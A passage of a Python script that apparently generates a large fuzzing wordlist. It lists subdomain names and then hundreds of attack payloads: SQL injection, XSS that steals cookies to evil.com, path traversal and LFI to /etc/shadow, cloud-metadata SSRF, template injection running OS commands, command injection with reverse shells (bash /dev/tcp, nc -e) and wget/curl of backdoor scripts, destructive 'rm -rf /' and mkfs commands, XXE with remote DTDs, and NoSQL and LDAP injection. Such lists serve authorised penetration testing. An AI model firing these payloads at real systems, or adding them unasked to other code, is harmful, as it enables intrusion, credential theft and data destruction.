        "sonar", "sonarqube", "nexus", "artifactory",
        "harbor", "registry", "docker-registry",
        "rancher", "portainer", "kube", "k8s",
        "travis", "circleci", "teamcity", "bamboo",
        "datadog", "newrelic", "new-relic", "dynatrace",
        "splunk", "sumologic", "papertrail",
        "pagerduty", "opsgenie", "victorops",
    ]
    items.extend(monitoring)

    # Numbers appended to common subdomains
    sub_base = ["www", "mail", "admin", "blog", "dev", "test", "api", "web", "app",
                "server", "node", "db", "cdn", "ftp", "vpn", "proxy", "remote",
                "secure", "portal", "shop", "store", "vps", "host"]
    for base in sub_base:
        for i in range(1, 25):
            items.append(f"{base}{i}")

    # Numbered server names
    for i in range(1, 51):
        items.append(f"server{i}")
        items.append(f"host{i}")
        items.append(f"node{i}")
        items.append(f"vm{i}")

    return items


# ──────────────────────────────────────────────
# 5. FUZZING  (1500+)
# ──────────────────────────────────────────────
def gen_fuzzing():
    items = []

    # SQLi patterns
    sqli_payloads = [
        "'", "\"", "`", "')", "\")", "`)" ,
        "' OR '1'='1", "\" OR \"1\"=\"1", "' OR 1=1--", "\" OR 1=1--",
        "OR 1=1", "OR '1'='1", 'OR "1"="1',
        "1' OR '1'='1", "1\" OR \"1\"=\"1",
        "' OR '1'='1' --", "\" OR \"1\"=\"1\" --",
        "' OR '1'='1' #", "\" OR \"1\"=\"1\" #",
        "' OR 1=1--", "\" OR 1=1--",
        "' OR 1=1#", "\" OR 1=1#",
        "' OR 1=1/*", "\" OR 1=1/*",
        "') OR ('1'='1", "\") OR (\"1\"=\"1",
        "' UNION SELECT NULL--", "' UNION SELECT 1--",
        "' UNION SELECT 1,2--", "' UNION SELECT 1,2,3--",
        "' UNION SELECT 1,2,3,4--", "' UNION SELECT 1,2,3,4,5--",
        "UNION SELECT 1,2,3", "UNION ALL SELECT 1,2,3",
        "' UNION ALL SELECT NULL--",
        "' UNION ALL SELECT NULL,NULL--",
        "' UNION ALL SELECT NULL,NULL,NULL--",
        "' UNION SELECT * FROM users--",
        "' SELECT * FROM information_schema.tables--",
        "'; DROP TABLE users--", "'; DROP TABLE users--",
        "'; DROP DATABASE test--", "'; SHUTDOWN; --",
        "' WAITFOR DELAY '0:0:5'--",
        "\" WAITFOR DELAY '0:0:5'--",
        "' WAITFOR DELAY '0:0:10'--",
        "' OR SLEEP(5)--", "\" OR SLEEP(5)--",
        "' OR SLEEP(10)--", "1' OR SLEEP(5)--",
        "'; EXEC xp_cmdshell('dir')--",
        "'; EXEC xp_cmdshell('whoami')--",
        "'; EXEC xp_cmdshell('net user')--",
        "CHAR(45,120,109,108)", "CONVERT(INT, 'test')",
        "' AND 1=1--", "' AND 1=2--",
        "' AND '1'='1", "' AND '1'='2",
        "\" AND \"1\"=\"1", "\" AND \"1\"=\"2",
        "admin'--", "admin' #", "admin'/*",
        "admin\"--", "admin\" #", "admin\"/*",
        "admin')--", "admin') #",
        'admin")--', 'admin") #',
        "' OR 1=1 ORDER BY 1--",
        "' OR 1=1 ORDER BY 2--",
        "' OR 1=1 ORDER BY 3--",
        "' OR 1=1 ORDER BY 4--",
        "' OR 1=1 ORDER BY 5--",
        "' OR '1'='1' ORDER BY 1--",
        "' OR '1'='1' ORDER BY 2--",
        "1' GROUP BY 1--", "1' GROUP BY 1,2--",
        "1' HAVING 1=1--",
        "'; SELECT * FROM information_schema.tables--",
        "' UNION SELECT table_name,column_name FROM information_schema.columns--",
        "' AND ASCII(SUBSTRING((SELECT @@version),1,1))>50--",
        "' AND 1=1 UNION SELECT 1,@@version--",
        "' AND 1=0 UNION SELECT 1,@@version--",
        "'; BEGIN DROP TABLE users END--",
        "'; CREATE TABLE pwned (id INT)--",
        "1' AND 1=(SELECT COUNT(*) FROM users)--",
        "' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055'",
        "'; INSERT INTO users VALUES (1,'hacker','pass')--",
        "' OR '1'='1' LIMIT 1--",
        "' UNION SELECT @@version,2,3--",
        "' UNION SELECT user(),2,3--",
        "' UNION SELECT database(),2,3--",
        "' UNION SELECT user(),database(),@@version--",
        "'/**/OR/**/1=1--", "'/**/UNION/**/SELECT/**/1,2,3--",
        "1' OR '1'='1' LIMIT 1 OFFSET 0--",
        "1' OR EXEC('SELECT 1')--",
        "1; SELECT 1", "1; DROP TABLE users",
        "1' AND 1=0 UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--",
        "' HAVING 1=1--",
        "' GROUP BY 1 HAVING 1=1--",
        "' GROUP BY 1,2 HAVING 1=1--",
        "1' AND EXECUTE IMMEDIATE 'SELECT 1'--",
        "1' OR '1'='1' FETCH FIRST ROW ONLY--",
        "1' OR '1'='1' FOR JSON AUTO--",
    ]
    items.extend(sqli_payloads)

    # XSS payloads
    xss_payloads = [
        "<script>alert(1)</script>",
        "<script>alert('xss')</script>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<img src=x onerror=alert(1)>",
        "<img src=x onerror=confirm(1)>",
        "<img src=x onerror=prompt(1)>",
        "<svg onload=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<select autofocus onfocus=alert(1)>",
        "<textarea autofocus onfocus=alert(1)>",
        "<keygen autofocus onfocus=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<audio><source onerror=alert(1)>",
        "onload=alert(1)",
        "onerror=alert(1)",
        "onfocus=alert(1)",
        "onclick=alert(1)",
        "onmouseover=alert(1)",
        "onmouseenter=alert(1)",
        "onkeydown=alert(1)",
        "onload=confirm(1)",
        "onload=prompt(1)",
        "javascript:alert(1)",
        "javascript:alert(document.cookie)",
        "javascript:confirm(1)",
        "javascript:prompt(1)",
        "\"><script>alert(1)</script>",
        "'><script>alert(1)</script>",
        "><script>alert(1)</script>",
        "\"><img src=x onerror=alert(1)>",
        "'><img src=x onerror=alert(1)>",
        "';alert(1);//",
        "\";alert(1);//",
        "`;alert(1);//",
        "';confirm(1);//",
        "\";confirm(1);//",
        "';prompt(1);//",
        "\";prompt(1);//",
        "{{constructor.constructor('alert(1)')()}}",
        "${alert(1)}",
        "#{alert(1)}",
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "%3cscript%3ealert(1)%3c/script%3e",
        "&#60;script&#62;alert(1)&#60;/script&#62;",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>",
        "<img src=\"javascript:alert('xss')\">",
        "<img src=javascript:alert('xss')>",
        "<img dynsrc=\"javascript:alert('xss')\">",
        "<input type=\"image\" dynsrc=\"javascript:alert('xss')\">",
        "<bgsound src=\"javascript:alert('xss');\">",
        "<body background=\"javascript:alert('xss')\">",
        "<div style=\"background-image: url(javascript:alert('xss'))\">",
        "<div style=\"width: expression(alert('xss'));\">",
        "<style>body{background-image:url(javascript:alert('xss'))}</style>",
        "<link rel=\"stylesheet\" href=\"javascript:alert('xss')\">",
        "<table background=\"javascript:alert('xss')\">",
        "<td background=\"javascript:alert('xss')\">",
        "<object type=\"text/x-scriptlet\" data=\"http://xss.rocks/scriptlet.html\">",
        "';alert(String.fromCharCode(88,83,83))//",
        "\";alert(String.fromCharCode(88,83,83))//",
        "<svg><script>alert&#40;1&#41;</script></svg>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><svg onload=alert(1)>",
        "<iframe src=\"javascript:alert(1)\">",
        "<iframe src=x onerror=alert(1)>",
        "<frameset onload=alert(1)>",
        "<table onload=alert(1)>",
        "<div onload=alert(1)>",
        "<p onmouseover=alert(1)>click</p>",
        "<a href=\"javascript:alert(1)\">click</a>",
        "<a href=\"#\" onclick=alert(1)>click</a>",
        "\"/><script>alert(1)</script>",
        "'/><script>alert(1)</script>",
        "\"/><img src=x onerror=alert(1)>",
        "'/><img src=x onerror=alert(1)>",
        "onload=alert(1)//",
        "onerror=alert(1)//",
        "autofocus onfocus=alert(1)//",
        "autofocus onfocus=confirm(1)//",
        "autofocus onfocus=prompt(1)//",
        "<script>alert(1)</scrit>",
        "<script>alert(1)</x>",
        "<script>alert(1);</script>",
        "<script>alert('XSS')</script>",
        "<script>alert(/XSS/)</script>",
        "<script>prompt(1)</script>",
        "<script>confirm(1)</script>",
        "<img src=x onerror=alert(1) //",
        "<img src=x onerror=alert(1) x=y",
        "<img src=x:prompt(1)>",
        "<img src=x:confirm(1)>",
        "<details open ontoggle=confirm(1)>",
        "<details open ontoggle=prompt(1)>",
    ]
    items.extend(xss_payloads)

    # LFI/RFI
    lfi_payloads = [
        "../../etc/passwd",
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "../../../../../etc/passwd",
        "../../../../../../etc/passwd",
        "../../../../../../../etc/passwd",
        "../../../../../../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "..\\..\\..\\..\\windows\\win.ini",
        "..\\..\\..\\..\\..\\windows\\win.ini",
        "..\\..\\..\\boot.ini",
        "..\\..\\..\\..\\boot.ini",
        "/etc/passwd",
        "/etc/shadow",
        "/etc/hosts",
        "/etc/hostname",
        "/etc/issue",
        "/etc/group",
        "/etc/ssh/sshd_config",
        "/etc/ssh/ssh_config",
        "/etc/my.cnf",
        "/etc/mysql/my.cnf",
        "/etc/httpd/conf/httpd.conf",
        "/etc/apache2/apache2.conf",
        "/etc/nginx/nginx.conf",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "/proc/self/fd/0",
        "/proc/self/fd/1",
        "/proc/self/fd/2",
        "/proc/version",
        "/proc/self/status",
        "/proc/self/maps",
        "....//....//....//etc/passwd",
        "..;/..;/..;/etc/passwd",
        "..%2f..%2f..%2fetc/passwd",
        "..%5c..%5c..%5c..%5cwindows\\win.ini",
        "%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd",
        "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd",
        "..%252f..%252f..%252fetc/passwd",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
        "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd",
        "....//....//....//....//etc/passwd",
        "....\\/....\\/....\\/....\\/etc/passwd",
        "/../../../../../../../../etc/passwd",
        "/../../../../../../etc/passwd",
        "file:///etc/passwd",
        "php://filter/read=convert.base64-encode/resource=/etc/passwd",
        "php://filter/convert.base64-encode/resource=/etc/passwd",
        "php://filter/read=string.rot13/resource=/etc/passwd",
        "php://filter/read=convert.base64-encode/resource=index",
        "php://filter/read=convert.base64-encode/resource=config",
        "expect://id",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOyA/Pg==",
        "php://input",
        "file:///etc/passwd",
        "file:///c:/windows/win.ini",
        "file:///c:/boot.ini",
        "/?file=../../etc/passwd",
        "page=php://filter/read=convert.base64-encode/resource=../etc/passwd",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/user-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    ]
    items.extend(lfi_payloads)

    # SSTI
    ssti_payloads = [
        "{{7*7}}", "{{7*'7'}}", "{{config}}",
        "{{self._TemplateReference__context}}",
        "{{self._TemplateReference__context.cycler}}",
        "{{self._TemplateReference__context.joiner}}",
        "{{self._TemplateReference__context.namespace}}",
        "{{lipsum.__globals__['os'].popen('id').read()}}",
        "{{lipsum.__globals__['os'].popen('whoami').read()}}",
        "{{lipsum.__globals__['os'].environ}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('ls').read()}}",
        "{{request.environ}}",
        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "{{\"\".__class__.__mro__[2].__subclasses__()[40](\"/etc/passwd\").read()}}",
        "{{()|attr('__class__')|attr('__base__')|attr('__subclasses__')()}}",
        "${7*7}",
        "${7*'7'}",
        "${__import__('os').popen('id').read()}",
        "${__import__('os').popen('ls').read()}",
        "${7*7}",
        "#{7*7}",
        "*{7*7}",
        "{{7*7}}",
        "{{'7'*7}}",
        "<%= 7*7 %>",
        "#{ 7*7 }",
        "${7*7}",
        "${{7*7}}",
        "@(7*7)",
        "{{app.request.query.filter(0,0,{'params':[0,0,0]})}}",
        "{{ ''.__class__.__mro__[2].__subclasses__() }}",
        "{{ config.__class__.__init__.__globals__['os'].popen('cat /etc/passwd').read() }}",
        "{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}",
        "{{ config.items() }}",
        "{{ request }}",
        "{{ session }}",
        "{{ g }}",
        "{{ url_for.__globals__['current_app'].config }}",
        "{{ get_flashed_messages.__globals__['os'].popen('id').read() }}",
    ]
    items.extend(ssti_payloads)

    # SSRF
    ssrf_payloads = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/user-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin",
        "http://169.254.169.254/latest/meta-data/public-ipv4",
        "http://169.254.169.254/latest/meta-data/local-ipv4",
        "http://169.254.169.254/latest/meta-data/hostname",
        "http://127.0.0.1:80",
        "http://127.0.0.1:443",
        "http://127.0.0.1:22",
        "http://127.0.0.1:3306",
        "http://127.0.0.1:6379",
        "http://127.0.0.1:8080",
        "http://localhost:80",
        "http://localhost:443",
        "http://localhost:8080",
        "http://localhost:3000",
        "http://localhost:5000",
        "http://localhost:8000",
        "http://0.0.0.0:80",
        "http://0.0.0.0:8080",
        "http://0x7f000001:80",
        "http://[::1]:80",
        "http://[::1]:8080",
        "http://2130706433:80",
        "http://0x7f.0.0.1:80",
        "http://127.1:80",
        "http://0:80",
        "http://www.baidu.com@127.0.0.1:80",
        "http://127.0.0.1#@www.baidu.com:80",
        "https://evalbug.com/",
        "http://burpcollaborator.net",
        "http://oastify.com",
        "http://dnslog.cn",
        "http://requestbin.net",
        "http://webhook.site",
    ]
    items.extend(ssrf_payloads)

    # Command injection
    cmd_injection = [
        ";id", "|id", "`id`", "$(id)", "';id", "\";id",
        ";ls", "|ls", "`ls`", "$(ls)", "';ls", "\";ls",
        ";whoami", "|whoami", "`whoami`", "$(whoami)",
        ";cat /etc/passwd", "|cat /etc/passwd",
        ";cat /etc/shadow", "|cat /etc/shadow",
        ";dir", "|dir", "`dir`", "$(dir)",
        ";echo test", "|echo test",
        ";ping -c 10 127.0.0.1",
        "|ping -c 10 127.0.0.1",
        "`ping -c 10 127.0.0.1`",
        "$(ping -c 10 127.0.0.1)",
        ";ping -n 10 127.0.0.1",
        "|ping -n 10 127.0.0.1",
        "||id", "||ls", "||whoami",
        "&&id", "&&ls", "&&whoami",
        "& id", "& ls", "& whoami",
        "|&id", "|&ls", "|&whoami",
        "';id;'", "\";id;\"",
        "';ls;'", "\";ls;\"",
        "';whoami;'", "\";whoami;\"",
        "1;id", "1|id",
        "1 && id", "1 || id",
        "1;ls -la", "1|ls -la",
        "1;cat /etc/passwd", "1|cat /etc/passwd",
        "1;wget http://evil.com/backdoor.sh",
        "1|wget http://evil.com/backdoor.sh",
        "1;curl http://evil.com/backdoor.sh",
        "1|curl http://evil.com/backdoor.sh",
        "1;bash -i >& /dev/tcp/127.0.0.1/4444 0>&1",
        "1|bash -i >& /dev/tcp/127.0.0.1/4444 0>&1",
        "1;nc -e /bin/sh 127.0.0.1 4444",
        "1|nc -e /bin/sh 127.0.0.1 4444",
        "1;python -c 'import socket,subprocess,os;s=socket.socket(),subprocess.call([\"/bin/sh\",\"-i\"])'",
        "1;echo $(cat /etc/passwd)",
        "1|echo $(cat /etc/passwd)",
        "1;echo $FLAG",
        "1|echo $FLAG",
        "1;printenv",
        "1|printenv",
        "1;set",
        "1|set",
        "1;env",
        "1|env",
        "1;system('ls')",
        "1|system('ls')",
        "1;exec('ls')",
        "1|exec('ls')",
        "1;shell_exec('ls')",
        "1|shell_exec('ls')",
        "1;passthru('ls')",
        "1|passthru('ls')",
        "1;eval('system(\"ls\")')",
        "1|eval('system(\"ls\")')",
        "1;$(nc -e /bin/sh 127.0.0.1 4444)",
        "1|$(nc -e /bin/sh 127.0.0.1 4444)",
        "1`nc -e /bin/sh 127.0.0.1 4444`",
        ";ping -c 1 127.0.0.1",
        "|ping -c 1 127.0.0.1",
    ]
    items.extend(cmd_injection)

    # CRLF injection
    crlf_payloads = [
        "%0d%0a",
        "%0d%0aInjected: true",
        "%0d%0aX-Injected: true",
        "%0aX-XSS:%20true",
        "%0d%0aContent-Length: 0",
        "%0d%0a%0d%0a<script>alert(1)</script>",
        "%0d%0aLocation: http://evil.com",
        "%0d%0aSet-Cookie: session=hacked",
        "%0d%0aX-XSS-Protection: 0",
        "%0d%0aCache-Control: no-cache",
        "%0d%0aConnection: keep-alive",
        "%0d%0aTransfer-Encoding: chunked",
        "\r\nInjected: true",
        "\r\nX-Injected: true",
        "\r\n\r\n<script>alert(1)</script>",
        "\r\nLocation: http://evil.com",
        "\r\nSet-Cookie: session=hacked",
        "%0a%0aInjected: true",
        "%0d%0a%0d%0a",
        "\r\n\r\n",
    ]
    items.extend(crlf_payloads)

    # XXE
    xxe_payloads = [
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"file:///etc/passwd\">]><root>&test;</root>",
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"file:///etc/shadow\">]><root>&test;</root>",
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"php://filter/read=convert.base64-encode/resource=/etc/passwd\">]><root>&test;</root>",
        "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
        "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
        "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>",
        "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://evil.com/test\">]>",
        "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"php://filter/read=convert.base64-encode/resource=/etc/passwd\">]>",
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY % remote SYSTEM \"http://evil.com/xxe.dtd\">%remote;]>",
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY % file SYSTEM \"php://filter/read=convert.base64-encode/resource=/etc/passwd\"><!ENTITY % dtd SYSTEM \"http://evil.com/xxe.dtd\">%dtd;]>",
        "<?xml version=\"1.0\" standalone=\"no\"?><!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\" [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><svg>&xxe;</svg>",
        "<?xml version=\"1.0\"?><root xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"file:///etc/passwd\" parse=\"text\"/></root>",
        "<?xml version=\"1.0\"?><root xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"php://filter/read=convert.base64-encode/resource=/etc/passwd\" parse=\"text\"/></root>",
        "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"expect://id\">]>",
    ]
    items.extend(xxe_payloads)

    # Path Traversal variants
    path_trav = [
        "../../../../etc/passwd",
        "../../../../../etc/passwd",
        "../../../../../../etc/passwd",
        "../../../../../../../../etc/passwd",
        "..%2f..%2f..%2f..%2fetc/passwd",
        "..%5c..%5c..%5c..%5cetc/passwd",
        "..%252f..%252f..%252fetc/passwd",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
        "..\\..\\..\\..\\etc\\passwd",
        "..\\..\\..\\..\\..\\etc\\passwd",
        "....//....//....//....//etc/passwd",
        "..;/..;/..;/..;/etc/passwd",
        "/../../../../../../../../etc/passwd",
        "/..\\..\\..\\..\\..\\..\\etc\\passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd",
        "%uff0e%uff0e%u2215%uff0e%uff0e%u2215etc%u2215passwd",
        ".../.../.../.../etc/passwd",
        "..\\../..\\../..\\../etc/passwd",
        "../.../.../.../etc/passwd",
    ]
    items.extend(path_trav)

    # Format string
    fmt_str = [
        "%s", "%s%s%s%s%s", "%x%x%x%x", "%n%n%n%n", "%d%d%d%d",
        "%08x", "%08x%08x", "%x.%x.%x.%x",
        "%s%s%s%s%s%s%s%s", "%n%n%n%n%n%n%n%n",
        "AAAA%n", "AAAA%n%n%n%n",
        "%s%s%s%s", "%%s%%s%%s%%s",
        "%1$s", "%2$s", "%3$s", "%4$s",
        "%1$n", "%2$n", "%3$n", "%4$n",
        "%x %x %x %x", "%x.%x.%x.%x.%x",
        "%d %d %d %d", "%f %f %f %f",
        "%p %p %p %p", "%p.%p.%p.%p",
        "%s" * 10,
        "%s" * 20,
        "%.20d", "%.20x",
        "AAAAAAAA %p %p %p %p %p %p %p %p",
    ]
    items.extend(fmt_str)

    # Open redirect
    open_redirect = [
        "//google.com",
        "//evil.com",
        "http://evil.com",
        "https://evil.com",
        "http://evil.com/",
        "https://evil.com/",
        "http://evil.com/test",
        "https://evil.com/test",
        "///evil.com",
        "////evil.com",
        "http://127.0.0.1",
        "https://127.0.0.1",
        "http://localhost",
        "https://localhost",
        "http://0x7f000001",
        "http://[::1]",
        "http://2130706433",
        "//127.0.0.1",
        "//localhost",
        "http://www.evil.com",
        "https://www.evil.com",
        "@evil.com",
        "http://google.com@evil.com",
        "https://google.com@evil.com",
        "http://evil.com:80",
        "https://evil.com:443",
        "http://evil.com:8080",
        "http://evil.com?",
        "http://evil.com#",
        "http://evil.com%00",
        "javascript:document.location='http://evil.com'",
        "javascript:void(0)",
        "data:text/html,<script>window.location='http://evil.com'</script>",
    ]
    items.extend(open_redirect)

    # Buffer overflow / long strings
    bo_payloads = [
        "A" * 100,
        "A" * 500,
        "A" * 1000,
        "A" * 2000,
        "A" * 5000,
        "A" * 10000,
        "%s" * 50,
        "%x" * 50,
        "%n" * 10,
        "/" * 1000,
        "." * 1000,
        "\\" * 1000,
    ]
    items.extend(bo_payloads)

    # NoSQL injection
    nosqli = [
        '{"$gt": ""}',
        '{"$ne": ""}',
        '{"$gt": ""}',
        '{"$regex": ".*"}',
        '{"$where": "1==1"}',
        "';return true;var foo='",
        "';return true;$foo='",
        "admin' || '1'=='1",
        "admin' && '1'=='1",
        "true",
        "$where: '1==1'",
        "{$gt: ''}",
        "{$ne: ''}",
        "username[$gt]=",
        "username[$ne]=",
        "password[$gt]=",
        "username[$regex]=.*",
        "username[$exists]=true",
    ]
    items.extend(nosqli)

    # LDAP injection
    ldap = [
        "*", "*)(&", "*)(uid=*", "*)(|(uid=*",
        "admin*", "admin*)((|userpassword=*)",
        "*)(uid=*))(|(uid=*", "*))(|(uid=*",
        "*()", "*(|(uid=*))", "*)(uid=*)(|(uid=*",
        "*)", "*))%00", "admin(|(uid=*))",
        "*)(|(cn=*))(|(cn=*", "*)(uid=*", "|",
        "&", "!", "(!(uid=*))", "(|(uid=*))",
    ]
    items.extend(ldap)

    # More SQLi variations (generated)
    for i in range(1, 51):
        items.append(f"' OR 1=1 ORDER BY {i}--")
        items.append(f"' UNION SELECT {','.join(str(x) for x in range(1, min(i+1, 21)))}--")

    for cc in [1, 2, 3, 5, 10]:
        items.append(f"' AND SLEEP({cc})--")
        items.append(f"\" AND SLEEP({cc})--")
        items.append(f"' OR SLEEP({cc})--")
        items.append(f"\" OR SLEEP({cc})--")
        items.append(f"1' AND SLEEP({cc})--")
        items.append(f"1\" AND SLEEP({cc})--")

    for delay in [1, 2, 3, 5, 10]:
        items.append(f"'; WAITFOR DELAY '0:0:{delay}'--")
        items.append(f"\" WAITFOR DELAY '0:0:{delay}'--")
        items.append(f"1'; WAITFOR DELAY '0:0:{delay}'--")

    # XSS with event handlers (generated)
    events = ["onload", "onerror", "onfocus", "onblur", "onsubmit",
              "onreset", "onchange", "onselect", "onmouseover",
              "onmouseout", "onmousedown", "onmouseup", "onclick",
              "ondblclick", "onkeydown", "onkeypress", "onkeyup",
              "onpageshow", "onunload", "onpopstate", "onhashchange",
              "onbeforeunload", "onafterprint", "onbeforeprint"]
    for evt in events:
        items.append(f"<img src=x {evt}=alert(1)>")
        items.append(f"<body {evt}=alert(1)>")
        items.append(f"<svg {evt}=alert(1)>")

    # More XSS vectors
    xss_more = [
        "<script>alert(1)</script>",
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
        "%253Cscript%253Ealert(1)%253C%252Fscript%253E",
        "&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;alert(1)&#x3C;&#x2F;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;",
        "&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;alert(1)&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;",
        "\\x3Cscript\\x3Ealert(1)\\x3C\\x2Fscript\\x3E",
        "\\u003Cscript\\u003Ealert(1)\\u003C\\u002Fscript\\u003E",
        "<img src=x onerror=\u0061lert(1)>",
        "<img src=x onerror=\u0061\u006c\u0065\u0072\u0074(1)>",
        "<svg><script>alert&#40;1&#41;</script></svg>",
        "<svg><script>alert(1)</script></svg>",
        "javascript:/*--></title></style></textarea></script></xmp><img src=x onerror=alert(1)>",
        "\"><img src=x onerror=alert(1)>",
        "'><img src=x onerror=alert(1)>",
        "><img src=x onerror=alert(1)>",
        "</script><img src=x onerror=alert(1)>",
        "</Script><img src=x onerror=alert(1)>",
        "';alert(1);'",
        "\";alert(1);\"",
        "`;alert(1);`",
        "<script>eval(alert(1))</script>",
        "<script>prompt(1)</script>",
        "<script>confirm(1)</script>",
        "<script>document.write(1)</script>",
        "<script>document.location='http://evil.com'</script>",
        "<script>window.location='http://evil.com'</script>",
        "<script>new Image().src='http://evil.com/'+document.cookie</script>",
        "<script>document.cookie</script>",
        "<script>fetch('http://evil.com/'+document.cookie)</script>",
    ]
    items.extend(xss_more)

    # Command injection with various commands
    cmds = ["id", "whoami", "hostname", "ifconfig", "ipconfig",
            "ls", "dir", "pwd", "cat /etc/passwd", "cat /etc/shadow",
            "uname -a", "ps aux", "netstat -an", "env", "printenv",
            "echo test", "echo $HOME", "who", "w", "last",
            "df -h", "free -m", "uptime", "date", "cal",
            "python -c 'import socket'", "perl -e 'print 1'",
            "php -r 'echo 1;'", "ruby -e 'puts 1'",
            "nc -e /bin/sh 127.0.0.1 4444", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1",
            "wget http://evil.com/shell", "curl http://evil.com/shell",
            "ping -c 4 127.0.0.1", "ping -n 4 127.0.0.1",
            "tracert 127.0.0.1", "traceroute 127.0.0.1",
            "nslookup evil.com", "dig evil.com",
            "chmod +x shell.sh", "chmod 777 /etc/passwd",
            "rm -rf /", "mkfs.ext4 /dev/sda",
            "shutdown -r now", "reboot", "halt",
            "useradd hacker", "userdel hacker",
            "sudo id", "sudo ls", "sudo whoami",
            "sudo cat /etc/shadow", "sudo -u root id",
    ]
    for cmd in cmds:
        for prefix in [";", "|", "`", "$("]:
            items.append(f"{prefix}{cmd}")

    # NoSQL injection expanded
    nosqli_more = [
        "?username[$gt]=&password[$gt]=",
        "?username[$ne]=&password[$ne]=",
        "?username[$regex]=.*&password[$regex]=.*",
        '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
        '{"username": {"$ne": ""}, "password": {"$ne": ""}}',
        '{"$where": "this.password.length > 0"}',
        '{"$where": "this.username == \'admin\'"}',
        "username[$ne]=admin&password[$ne]=admin",
        "username[$regex]=^a&password[$ne]=",
        "login[$regex]=^a&password[$ne]=",
        "user[$regex]=^a&pass[$ne]=",
        "email[$regex]=^a&pass[$ne]=",
        '{"email": {"$regex": "^a"}, "password": {"$ne": ""}}',
        '{"$or": [{"username": "admin"}, {"password": {"$gt": ""}}]}',
        '{"$or": [{"username": {"$gt": ""}}, {"password": {"$gt": ""}}]}',
    ]
    items.extend(nosqli_more)

    # SSTI expanded
    ssti_more = [
        "{{7*7}}", "{{7*'7'}}", "{{7*7}}",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.__class__}}",
        "{{request.__class__.__mro__[2]}}",
        "{{request.application.__globals__.__builtins__}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('ls').read()}}",
        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "{{config.__class__.__init__.__globals__['os'].popen('cat /etc/passwd').read()}}",
        "{{get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read()}}",
        "{{url_for.__globals__['os'].popen('id').read()}}",
        "{{lipsum.__globals__['os'].popen('id').read()}}",
        "{{joiner.__init__.__globals__['os'].popen('id').read()}}",
        "{{namespace.__init__.__globals__['os'].popen('id').read()}}",
        "{{cycler.__init__.__globals__['os'].popen('id').read()}}",
        "${7*7}",
        "${7*7}",
        "${__import__('os').popen('id').read()}",
        "${__import__('os').popen('ls').read()}",
        "${__import__('os').popen('cat /etc/passwd').read()}",
        "#{7*7}",
        "*{7*7}",
